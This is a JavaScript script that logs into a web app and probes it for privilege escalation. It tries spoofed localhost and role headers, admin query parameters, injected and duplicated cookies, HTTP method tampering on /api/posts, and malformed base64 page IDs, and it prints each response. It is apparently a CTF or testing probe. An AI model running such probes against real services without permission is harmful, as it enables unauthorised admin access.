import { req, login, register, posts, me, b64 } from './cli.mjs';

const u = await login('u6677', 'Passw0rd!');
const sid = u.sid;
console.log('base sid', sid, (await me(sid)).text);

console.log('\n=== 1) header-based privilege ===');
for (const h of [
  { 'X-Forwarded-For': '127.0.0.1' },
  { 'X-Real-IP': '127.0.0.1' },
  { 'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1' },
  { 'X-Forwarded-Host': 'localhost' },
  { 'X-Admin': '1' },
  { 'X-Role': 'admin' },
  { 'X-User': 'admin' },
  { 'X-Username': 'admin' },
  { 'Role': 'admin' },
  { 'X-Forwarded-For': 'localhost' },
  { 'Forwarded': 'for=127.0.0.1' },
  { 'X-Originating-IP': '127.0.0.1' },
  { 'Client-IP': '127.0.0.1' },
]) {
  const r = await req('/api/me', { sid, headers: h });
  console.log(JSON.stringify(h), '->', r.status, r.text);
}

console.log('\n=== 2) query params on /api/me ===');
for (const q of ['?username=admin', '?user=admin', '?role=admin', '?admin=1', '?debug=1', '?as=admin']) {
  const r = await req('/api/me' + q, { sid });
  console.log(q, '->', r.status, r.text);
}

console.log('\n=== 3) cookie variants ===');
for (const c of [
  'sid=' + sid + '; role=admin',
  'sid=' + sid + '; user=admin',
  'user=admin; sid=' + sid,
  'sid=' + sid + '; username=admin',
  'sid=' + sid + '; admin=1',
  'sid=' + sid + '; ' + sid,
  'sid=' + sid + '; sid=admin',
  'sid=admin; sid=' + sid,
]) {
  const r = await req('/api/me', { headers: { Cookie: c } });
  console.log(c.replace(sid, 'SID'), '->', r.status, r.text);
}

console.log('\n=== 4) methods on /api/posts ===');
for (const m of ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS', 'HEAD']) {
  const r = await req('/api/posts?page_id=MQ==', { sid, method: m, body: m === 'POST' || m === 'PUT' ? { page_id: 'MQ==', content: 'x', author: 'admin' } : undefined });
  console.log(m, '->', r.status, r.text.slice(0, 200).replace(/\n/g, ' '));
}

console.log('\n=== 5) base64 leniency ===');
for (const p of ['MQ', 'MQ=', 'MQ===', 'MQ====', 'M Q = =', 'MQ==\n', 'MQ==x', 'MQ==\t']) {
  const r = await posts(sid, p);
  console.log(JSON.stringify(p), '->', r.status, r.text.slice(0, 120));
}
